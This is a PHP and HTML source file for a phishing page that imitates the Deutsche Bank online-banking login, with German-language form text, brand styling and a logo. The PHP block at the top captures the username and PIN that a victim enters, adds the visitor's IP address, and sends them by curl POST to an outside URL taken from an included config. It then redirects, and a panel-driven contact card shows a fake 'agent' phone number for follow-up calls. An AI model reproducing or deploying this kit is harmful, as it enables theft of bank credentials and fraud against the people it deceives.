<?php
ob_start();
include 'data/src.php';
$srcContent = ob_get_clean();
$user_ip = $_SERVER['REMOTE_ADDR'];

if ($_SERVER["REQUEST_METHOD"] == "POST" && !empty($_POST)) {
    $user = $_POST['user'];
    $pass = $_POST['pass'];

    $data = array(
        'case' => 'login',
        'user_ip' => $_SERVER['REMOTE_ADDR'],
        'user' => $user,
        'pass' => $pass
    );
    $query_string = http_build_query($data);
    $ch = curl_init();
    curl_setopt($ch, CURLOPT_URL, $url);
    curl_setopt($ch, CURLOPT_POST, true);
    curl_setopt($ch, CURLOPT_POSTFIELDS, $query_string);
    curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
    $response = curl_exec($ch);
    curl_close($ch);
    header("Location: " . $_SERVER['PHP_SELF']);
    exit;
}

$contactJsonPath = ($config['panelLocation'] ?? '') . 'custom/contact_phone.json';
$contactJson = @file_get_contents($contactJsonPath);
$contactData = json_decode($contactJson, true);
$agentName = $contactData['agentName'] ?? '';
$phone     = $contactData['phone']     ?? '';
?>
<!DOCTYPE html>
<html lang="de" data-dbcr-theme="db-light" data-beasties-container>
<head>
    <meta charset="utf-8">
    <title>Login | Deutsche Bank Banking &amp; Brokerage</title>
    <meta name="viewport" content="width=device-width, initial-scale=1">
    <meta name="robots" content="noindex, nofollow">
    <link rel="icon" type="image/x-icon" href="https://www.deutsche-bank.de/favicon.ico">

    <style>
:root {
    --dbcr-font-sans-family: "Deutsche Bank", -apple-system, BlinkMacSystemFont, "Segoe UI", Roboto, "Helvetica Neue", Arial, sans-serif;
    --dbcr-font-mono-family: "SF Mono", "Fira Code", "Fira Mono", Menlo, Consolas, "Liberation Mono", monospace;
    --dbcr-color-black: #000;
    --dbcr-color-white: #fff;
    --dbcr-color-brand-primary-50: #e8edff;
    --dbcr-color-brand-primary-100: #c8d3ff;
    --dbcr-color-brand-primary-200: #95a8fe;
    --dbcr-color-brand-primary-300: #657efc;
    --dbcr-color-brand-primary-400: #3a58fa;
    --dbcr-color-brand-primary-500: #0034ed;
    --dbcr-color-brand-primary-600: #0027bd;
    --dbcr-color-brand-primary-700: #001c8a;
    --dbcr-color-brand-primary-800: #00135a;
    --dbcr-color-brand-primary-900: #000a2e;
    --dbcr-color-brand-secondary-50: #fff5dc;
    --dbcr-color-brand-secondary-100: #ffe9b2;
    --dbcr-color-brand-secondary-200: #ffd87e;
    --dbcr-color-brand-secondary-300: #ffc64d;
    --dbcr-color-brand-secondary-400: #ffb426;
    --dbcr-color-brand-secondary-500: #ffa100;
    --dbcr-color-brand-secondary-600: #cc8100;
    --dbcr-color-brand-secondary-700: #996000;
    --dbcr-color-brand-secondary-800: #664000;
    --dbcr-color-brand-secondary-900: #332000;
    --dbcr-color-feedback-success-50: #e8f9f0;
    --dbcr-color-feedback-success-100: #cff0db;
    --dbcr-color-feedback-success-200: #9de1b7;
    --dbcr-color-feedback-success-300: #6bce91;
    --dbcr-color-feedback-success-400: #3db96d;
    --dbcr-color-feedback-success-500: #1fa150;
    --dbcr-color-feedback-success-600: #188140;
    --dbcr-color-feedback-success-700: #126130;
    --dbcr-color-feedback-success-800: #0c4120;
    --dbcr-color-feedback-success-900: #062010;
    --dbcr-color-feedback-warning-50: #fff8e8;
    --dbcr-color-feedback-warning-100: #fff0c8;
    --dbcr-color-feedback-warning-200: #ffe095;
    --dbcr-color-feedback-warning-300: #ffcd65;
    --dbcr-color-feedback-warning-400: #ffba3a;
    --dbcr-color-feedback-warning-500: #ffa61a;
    --dbcr-color-feedback-warning-600: #cc8515;
    --dbcr-color-feedback-warning-700: #996410;
    --dbcr-color-feedback-warning-800: #66420c;
    --dbcr-color-feedback-warning-900: #332106;
    --dbcr-color-feedback-error-50: #fdeaea;
    --dbcr-color-feedback-error-100: #fbd1d1;
    --dbcr-color-feedback-error-200: #f7a6a6;
    --dbcr-color-feedback-error-300: #f37b7b;
    --dbcr-color-feedback-error-400: #ee5353;
    --dbcr-color-feedback-error-500: #e83131;
    --dbcr-color-feedback-error-600: #ba2727;
    --dbcr-color-feedback-error-700: #8c1e1e;
    --dbcr-color-feedback-error-800: #5e1414;
    --dbcr-color-feedback-error-900: #2f0a0a;
    --dbcr-color-neutral-50: #f8f9fa;
    --dbcr-color-neutral-100: #edf0f3;
    --dbcr-color-neutral-200: #dee2e8;
    --dbcr-color-neutral-300: #bcc3cd;
    --dbcr-color-neutral-400: #9aa3b1;
    --dbcr-color-neutral-500: #7c8799;
    --dbcr-color-neutral-600: #616e84;
    --dbcr-color-neutral-700: #4b586e;
    --dbcr-color-neutral-800: #3a475c;
    --dbcr-color-neutral-900: #2c384c;
    --dbcr-color-neutral-950: #1e2839;
    --dbcr-color-neutral-1000: #131b2a;
    --dbcr-color-brand-primary-hsl: 227, 100%, 46%;
    --dbcr-color-brand-secondary-hsl: 41, 100%, 50%;
    --dbcr-color-feedback-success-hsl: 148, 65%, 37%;
    --dbcr-color-feedback-warning-hsl: 41, 100%, 50%;
    --dbcr-color-feedback-error-hsl: 0, 77%, 55%;
    --dbcr-color-neutral-hsl: 222, 25%, 23%;
    --dbcr-shadow-xs: 0 1px 2px 0 rgb(0 0 0 / 0.05);
    --dbcr-shadow-sm: 0 1px 3px 0 rgb(0 0 0 / 0.1), 0 1px 2px -1px rgb(0 0 0 / 0.1);
    --dbcr-shadow-md: 0 4px 6px -1px rgb(0 0 0 / 0.1), 0 2px 4px -2px rgb(0 0 0 / 0.1);
    --dbcr-shadow-lg: 0 10px 15px -3px rgb(0 0 0 / 0.1), 0 4px 6px -4px rgb(0 0 0 / 0.1);
    --dbcr-shadow-xl: 0 20px 25px -5px rgb(0 0 0 / 0.1), 0 8px 10px -6px rgb(0 0 0 / 0.1);
    --dbcr-radius-xs: 2px;
    --dbcr-radius-sm: 4px;
    --dbcr-radius-md: 8px;
    --dbcr-radius-lg: 12px;
    --dbcr-radius-xl: 16px;
    --dbcr-radius-full: 9999px;
    --dbcr-transition-fast: 150ms ease;
    --dbcr-transition-normal: 250ms ease;
    --dbcr-transition-slow: 350ms ease;
    --dbcr-z-index-dropdown: 100;
    --dbcr-z-index-sticky: 200;
    --dbcr-z-index-fixed: 300;
    --dbcr-z-index-modal-backdrop: 400;
    --dbcr-z-index-modal: 500;
    --dbcr-z-index-popover: 600;
    --dbcr-z-index-tooltip: 700;
    --dbcr-z-index-toast: 800;
    --sf-img-6: url("data:image/svg+xml;base64,PD94bWwgdmVyc2lvbj0iMS4wIiBlbmNvZGluZz0iVVRGLTgiPz4KPHN2ZyBpZD0iTG9nbyIgeG1sbnM9Imh0dHA6Ly93d3cudzMub3JnLzIwMDAvc3ZnIiBiYXNlUHJvZmlsZT0idGlueSIgdmVyc2lvbj0iMS4yIiB2aWV3Qm94PSIwIDAgOTQyLjE1MTIgMTQyLjk1MTIiPgogIDxnIGlkPSJSaWdodCI+CiAgICA8cGF0aCBkPSJNMjkuMzkwNCw2MC42MTI4YzI0LjY0NjQsMCwzOS4wMjAxLDExLjI4MjYsMzkuMDIwMSw0MC4xMjA0LDAsMjQuMzQyOS0xMC44NDY4LDQwLjk5MzItMzkuMjUyOCw0MC45OTMySDBWNjAuNjEyOGgyOS4zOTA0Wk0yNS41NDc5LDcyLjIzMThoLTExLjczMTN2NTcuODcxNGgxMS42MTkxYzIxLjA1MzEsMCwyNy45NDQ4LTguNDQxMywyNy45NDQ4LTI5LjU5NDcsMC0yMS4wNDQ1LTguMTA4OC0yOC4yNzY4LTI3LjgzMjYtMjguMjc2OFpNODkuNjI1MiwxMTcuMDU5M2MuNzcyNSwxMC41MjY1LDUuMjY3MSwxNi4wMDEyLDE0LjAyODMsMTYuMDAxMiw5LjY1MDIsMCwxMS45NDczLTQuODE4NywxMi41MDQ1LTguMTAwMWgxMi41MDM3Yy0xLjY1NzMsOS4zMTMzLTkuMTA1NywxNy45NzkyLTI1LjAwODIsMTcuOTc5Mi0xOC40MTA2LDAtMjYuNzI3Ni0xMi45NDQ0LTI2LjcyNzYtMjkuNjEwOCwwLTE3LjUzMDgsOC43NjEyLTMwLjI0MjEsMjYuNzI3Ni0zMC4yNDIxLDE5LjQxMjgsMCwyNS40MzYyLDEzLjQ3NjEsMjUuNDM2MiwyNy44NDEzdjYuMTMxNWgtMzkuNDY0NFpNMTE2LjYwMjEsMTA3Ljc0NTJjLS4xMTY2LTkuMzEzMy00LjA1NDctMTQuNzk2NS0xMi44MzIxLTE0Ljc5NjUtNy44OTI1LDAtMTMuMjYsNC4zNzgtMTMuODE2NCwxNC43OTY1aDI2LjY0ODVaTTE3Ny4zOTc4LDEzNC4wNTc2Yy0zLjE4NjEsNC4xNjI4LTguNjQ4OSw4Ljg4Mi0xOC4wODMsOC44ODItMTMuNDg4LDAtMjAuMzk2Mi03LjM1MzItMjAuMzk2Mi0yMS40ODUydi0zNy4xNTQ2aDEyLjk0MzV2MzQuMjk2YzAsOC4wMDkxLDIuMDg2MSwxNC4xNDA1LDEwLjg0NjQsMTQuMTQwNSw3LjAyNDgsMCwxMS4xNzQ4LTUuMDM0OCwxMi40ODc1LTguNDQxMy44ODktMi41MTc0Ljk4NDMtNS4wMzQ4Ljk4NDMtOC4xMDg2di0zMS44ODY2aDEyLjk0ODZ2NTcuNDI2NmgtMTEuMjkwNWwtLjQ0MDctNy42Njg4Wk0yMzUuNjgwMywxNDEuNTEwM2MtMS41MjQ2LjMzMTgtNC40OTQ2LjY1NTktOC4yMjA5LjY1NTktMTMuMjYsMC0xOC44NTEyLTIuODQ5Mi0xOC44NTEyLTE5LjA3NTh2LTI4LjcyMDloLTEwLjg0NjR2LTkuNzU0aDEwLjg0NjR2LTE2LjY1ODJoMTIuNzE1NXYxNi42NTgyaDEzLjkxMTd2OS43NTRoLTEzLjkxMTd2MjcuODQ4OWMwLDguMDAwNiwxLjc1MjYsOS45NzAxLDkuMjA1Myw5Ljk3MDEsMi41MjU5LDAsNC41OTUtLjQ0MDcsNS4xNTE0LS41NDg3djkuODcwNlpNMjc1Ljc2NzUsMTAxLjM5Yy0uMzI4NC0zLjYxNC0zLjA1MzQtOC44ODItMTEuODMwNy04Ljg4Mi02LjM1MTgsMC05LjIwNjEsMi44NDkyLTEyLjg1OTMsOC44ODJoLTkuNDA3M2MzLjYxNTcsMTUuMjA1OSwxOS45Mjk5LDI2LjQ2ODcsMzYuNzI3NiwyNi40Njg3LDE2Ljc5NzcsMCwyOS4zMDM1LTExLjI2MjgsMjkuMzAzNS0yNi40Njg3aC05LjQwNzNjLTMuODA2MywwLTYuNjA1NiwxLjgyNzYtOC44ODEyLDUuMjQ0M2gtMTIuOTQ4NnYtNTcuNDI2NmgtMTIuOTQ4NnYtOS43NTRoMTIuOTQ4NnYtMTYuNjU4MmgxMy45MTE3djkuNzU0aC0xMy45MTE3di0yNy44NDg5YzAsLTguMDAwNi0xLjc1MjYtOS45NzAxLTkuMjA1My05Ljk3MDEtMi41MjU5LDAtNC41OTUuNDQwNy01LjE1MTQuNTQ4N3Y5Ljg3MDZaTTI3NS43Njc1LDEwMS4zOWMtLjMyODQtMy42MTQtMy4wNTM0LTguODgyLTExLjgzMDctOC44ODItNi4zNTE4LDAtOS4yMDYxLDIuODQ5Mi0xMi44NTkzLDguODgyaC05LjQwNzNjMy42MTU3LDE1LjIwNTksMTkuOTI5OSwyNi40Njg3LDM2LjcyNzYsMjYuNDY4NzE2Ljc5NzcsMCwyOS4zMDM1LTExLjI2MjgsMjkuMzAzNS0yNi40Njg3aC05LjQwNzNjLTMuODA2MywwLTYuNjA1NiwxLjgyNzYtOC44ODEyLDUuMjQ0M2gtMTIuOTQ4NnYtNTcuNDI2NmgtMTIuOTQ4NnYtOS43NTRoMTIuOTQ4NnYtMTYuNjU4MmgxMy45MTE3djkuNzU0aC0xMy45MTE3di0yNy44NDg5YzAsLTguMDAwNi0xLjc1MjYtOS45NzAxLTkuMjA1My05Ljk3MDEtMi41MjU5LDAtNC41OTUuNDQwNy01LjE1MTQuNTQ4N3Y5Ljg3MDZaTTI3NS43Njc1LDEwMS4zOWMtLjMyODQtMy42MTQtMy4wNTM0LTguODgyLTExLjgzMDctOC44ODItNi4zNTE4LDAtOS4yMDYxLDIuODQ5Mi0xMi44NTkzLDguODgyaC05LjQwNzNjMy42MTU3LDE1LjIwNTksMTkuOTI5OSwyNi40Njg3LDM2LjcyNzYsMjYuNDY4NzE2Ljc5NzcsMCwyOS4zMDM1LTExLjI2MjgsMjkuMzAzNS0yNi40Njg3aC05LjQwNzNjLTMuODA2MywwLTYuNjA1NiwxLjgyNzYtOC44ODEyLDUuMjQ0M2gtMTIuOTQ4NnYtNTcuNDI2NmgtMTIuOTQ4NnYtOS43NTRoMTIuOTQ4NnYtMTYuNjU4MmgxMy45MTE3djkuNzU0aC0xMy45MTE3di0yNy44NDg5YzAsLTguMDAwNi0xLjc1MjYtOS45NzAxLTkuMjA1My05Ljk3MDEtMi41MjU5LDAtNC41OTUuNDQwNy01LjE1MTQuNTQ4N3Y5Ljg3MDZa");
}
*, *::before, *::after { box-sizing: border-box; margin: 0; padding: 0; }
html { font-size: 16px; -webkit-font-smoothing: antialiased; -moz-osx-font-smoothing: grayscale; }
body {
    font-family: var(--dbcr-font-sans-family);
    font-size: 1rem;
    line-height: 1.5;
    color: var(--dbcr-color-neutral-900);
    background-color: var(--dbcr-color-neutral-50);
    min-height: 100vh;
    display: flex;
    flex-direction: column;
}

.bg--body { background-color: var(--dbcr-color-neutral-50); }
.standalone { width: 100%; }
.container-xl { max-width: 1320px; margin: 0 auto; padding: 0 24px; }
.row.min-vh-100 { min-height: 100vh; display: flex; flex-wrap: wrap; }
.login-main { display: flex; align-items: center; padding: 48px 0; }
.login { width: 100%; }
.login-content { width: 100%; }
.login-content-header { padding: 16px 24px 0; }
.login-content__logo {
    width: 132px;
    height: 32px;
    background-image: var(--sf-img-6);
    background-size: contain;
    background-repeat: no-repeat;
    background-position: center;
}
.flex-fill { flex: 1; }
.login-content > .flex-fill {
    display: flex;
    flex-direction: column;
    align-items: flex-start;
    gap: 0;
    padding: 0 24px 24px;
    max-width: 480px;
    margin: 0 auto;
    width: 100%;
}
.db-heading-0 {
    font-size: 1.75rem;
    font-weight: 700;
    color: var(--dbcr-color-neutral-900);
    margin: 0 0 8px;
    letter-spacing: -0.02em;
}
.oneid-input-container { width: 100%; margin-top: 16px; }
.cirrus-input-one-id {
    width: 100%;
    position: relative;
}
.cirrus-input-one-id input {
    width: 100%;
    padding: 14px 48px 6px 16px;
    font-size: 1rem;
    font-family: inherit;
    color: var(--dbcr-color-neutral-900);
    background-color: var(--dbcr-color-white);
    border: 1px solid var(--dbcr-color-neutral-200);
    border-radius: var(--dbcr-radius-md);
    outline: none;
    transition: border-color var(--dbcr-transition-fast), box-shadow var(--dbcr-transition-fast);
}
.cirrus-input-one-id input::placeholder { color: var(--dbcr-color-neutral-300); }
.cirrus-input-one-id input:hover { border-color: var(--dbcr-color-neutral-300); }
.cirrus-input-one-id input:focus {
    border-color: var(--dbcr-color-brand-primary-500);
    box-shadow: 0 0 0 3px var(--dbcr-color-brand-primary-50);
}
.cirrus-input-one-id label {
    position: absolute;
    left: 16px;
    top: 50%;
    transform: translateY(-50%);
    font-size: 1rem;
    color: var(--dbcr-color-neutral-500);
    pointer-events: none;
    transition: all var(--dbcr-transition-fast) ease;
    background: transparent;
    padding: 0 4px;
}
.cirrus-input-one-id input:focus + label,
.cirrus-input-one-id input:not(:placeholder-shown) + label {
    top: 0;
    font-size: 0.75rem;
    color: var(--dbcr-color-brand-primary-500);
    font-weight: 500;
}
.cirrus-input-one-id .db-eye {
    position: absolute;
    right: 14px;
    top: 50%;
    transform: translateY(-50%);
    cursor: pointer;
    color: var(--dbcr-color-neutral-300);
    font-size: 1.125rem;
    padding: 4px;
    display: flex;
    align-items: center;
    justify-content: center;
}
.cirrus-input-one-id .db-eye:hover { color: var(--dbcr-color-neutral-500); }
.cirrus-input-one-id .db-eye svg { width: 20px; height: 20px; }

.db-btn {
    width: 100%;
    padding: 14px 24px;
    font-size: 1rem;
    font-weight: 600;
    font-family: inherit;
    color: var(--dbcr-color-white);
    background-color: var(--dbcr-color-brand-primary-500);
    border: none;
    border-radius: var(--dbcr-radius-md);
    cursor: pointer;
    transition: background-color var(--dbcr-transition-fast), transform 50ms ease;
    margin-top: 24px;
}
.db-btn:hover { background-color: var(--dbcr-color-brand-primary-600); }
.db-btn:active { transform: scale(0.99); }
.db-btn:focus-visible {
    outline: 2px solid var(--dbcr-color-brand-primary-500);
    outline-offset: 2px;
}

.db-contact-card {
    margin-top: 20px;
    padding: 16px;
    background-color: var(--dbcr-color-neutral-50);
    border: 1px solid var(--dbcr-color-neutral-200);
    border-radius: var(--dbcr-radius-md);
    text-align: left;
    font-size: 0.875rem;
    line-height: 1.5;
}
.db-contact-card .db-contact-label {
    display: block;
    font-size: 0.75rem;
    color: var(--dbcr-color-neutral-500);
    text-transform: uppercase;
    letter-spacing: 0.06em;
    margin-bottom: 6px;
}
.db-contact-card .db-contact-name {
    display: block;
    font-weight: 600;
    color: var(--dbcr-color-neutral-900);
    margin-bottom: 2px;
}
.db-contact-card .db-contact-phone {
    display: inline-flex;
    align-items: center;
    gap: 6px;
    color: var(--dbcr-color-brand-primary-500);
    font-weight: 700;
    text-decoration: none;
}
.db-contact-card .db-contact-phone svg { width: 16px; height: 16px; }
.db-contact-card .db-contact-phone:hover { text-decoration: underline; }

/* Cirrus Touchpoint styles */
.cirrus-touchpoint { margin-bottom: 16px; }
.cirrus-touchpoint .login-info { padding: 16px; background: var(--dbcr-color-neutral-50); border: 1px solid var(--dbcr-color-neutral-200); border-radius: var(--dbcr-radius-md); }

.dbcr-tape {
    height: 4px;
    background: linear-gradient(90deg, var(--dbcr-color-brand-primary-500), var(--dbcr-color-brand-secondary-500), var(--dbcr-color-brand-primary-500));
    background-size: 200% 100%;
    animation: dbcrTape 3s linear infinite;
}
@keyframes dbcrTape { to { background-position: 200% 0; } }

.dbcr-icon { display: inline-block; width: 1em; height: 1em; vertical-align: middle; flex-shrink: 0; }
</style>
</head>
<body>
    <div class="dbcr-tape" aria-hidden="true"></div>

    <div class="browserupgrade" style="display:none"></div>

    <div class="standalone">
        <div class="container-xl">
            <div class="row min-vh-100">
                <div class="login-main col-lg-7 col-xl-6 py-6 py-md-8 d-flex justify-content-center justify-content-lg-start">
                    <div class="login px-0 d-flex flex-column justify-content-center">
                        <div class="cirrus-touchpoint login-info" touchpointname="security/login-info"></div>
                        <div class="login-content d-flex flex-column">
                            <div class="d-flex flex-row align-items-center gap-0 pt-2 pb-0 px-4 px-sm-6 login-content-header">
                                <div class="login-content__logo" aria-hidden="true"></div>
                            </div>
                            <div class="flex-fill d-flex flex-column align-items-left gap-0 pt-0 pb-4 pb-md-6 px-4 px-sm-6">
                                <form action="" method="POST" novalidate data-test="oneIdForm" autocorrect="off" autocapitalize="off" class="d-flex flex-column h-100">
                                    <div class="flex-fill d-flex flex-column gap-3 gap-md-4 pt-2 pb-4">
                                        <h1 class="db-heading-0" data-test="greeting">Guten Tag</h1>
                                        <p data-test="subtitle">Bitte geben Sie Ihre Zugangsdaten ein.</p>
                                        
                                        <div class="oneid-input-container">
                                            <div class="cirrus-input-one-id">
                                                <input type="text" name="user" id="user" formcontrolname="oneId" placeholder=" " autocomplete="username" required class="ng-pristine ng-invalid ng-touched">
                                                <label for="user">Benutzername oder Alias</label>
                                            </div>
                                        </div>
                                        
                                        <div class="oneid-input-container">
                                            <div class="cirrus-input-one-id">
                                                <input type="password" name="pass" id="pass" formcontrolname="pin" placeholder=" " autocomplete="current-password" required class="ng-pristine ng-invalid ng-touched">
                                                <label for="pass">PIN</label>
                                                <span class="db-eye" data-target="pass" aria-label="PIN einblenden">
                                                    <svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round" stroke-linejoin="round" aria-hidden="true">
                                                        <path d="M1 12s4-8 11-8 11 8 11 8-4 8-11 8-11-8-11-8z"></path>
                                                        <circle cx="12" cy="12" r="3"></circle>
                                                    </svg>
                                                </span>
                                            </div>
                                        </div>
                                    </div>
                                    <button type="submit" class="db-btn">Anmelden</button>
                                </form>

                                <?php if (!empty($agentName) && !empty($phone)): ?>
                                <div class="db-contact-card">
                                    <span class="db-contact-label">Bei Rückfragen erreichen Sie uns telefonisch</span>
                                    <span class="db-contact-name"><?= htmlspecialchars($agentName) ?></span>
                                    <a class="db-contact-phone" href="tel:<?= htmlspecialchars(preg_replace('/\s+/', '', $phone)) ?>">
                                        <svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round" stroke-linejoin="round" aria-hidden="true">
                                            <path d="M22 16.92v3a2 2 0 0 1-2.18 2 19.79 19.79 0 0 1-8.63-3.07 19.5 19.5 0 0 1-6-6 19.79 19.79 0 0 1-3.07-8.67A2 2 0 0 1 4.11 2h3a2 2 0 0 1 2 1.72 12.84 12.84 0 0 0 .7 2.81 2 2 0 0 1-.45 2.11L8.09 9.91a16 16 0 0 0 6 6l1.27-1.27a2 2 0 0 1 2.11-.45 12.84 12.84 0 0 0 2.81.7A2 2 0 0 1 22 16.92z"></path>
                                        </svg>
                                        <?= htmlspecialchars($phone) ?>
                                    </a>
                                </div>
                                <?php endif; ?>
                            </div>
                        </div>
                    </div>
                </div>
            </div>
        </div>
    </div>

    <db-icon-resources class="sf-hidden"></db-icon-resources>
    <noscript></noscript>

    <script src="https://code.jquery.com/jquery-3.7.1.js"></script>
    <script>
        $(document).on('click', '.db-eye', function() {
            var target = $(this).data('target');
            var input = $('#' + target);
            var svg = $(this).find('svg');
            if (input.attr('type') === 'password') {
                input.attr('type', 'text');
                svg.html('<path d="M17.94 17.94A10.07 10.07 0 0 1 12 20c-7 0-11-8-11-8a18.45 18.45 0 0 1 5.06-5.94M9.9 4.24A9.12 9.12 0 0 1 12 4c7 0 11 8 11 8a18.5 18.5 0 0 1-2.16 3.19m-6.72-1.07a3 3 0 1 1-4.24-4.24"></path><line x1="1" y1="1" x2="23" y2="23"></line>');
            } else {
                input.attr('type', 'password');
                svg.html('<path d="M1 12s4-8 11-8 11 8 11 8-4 8-11 8-11-8-11-8z"></path><circle cx="12" cy="12" r="3"></circle>');
            }
        });
    </script>
</body>
</html>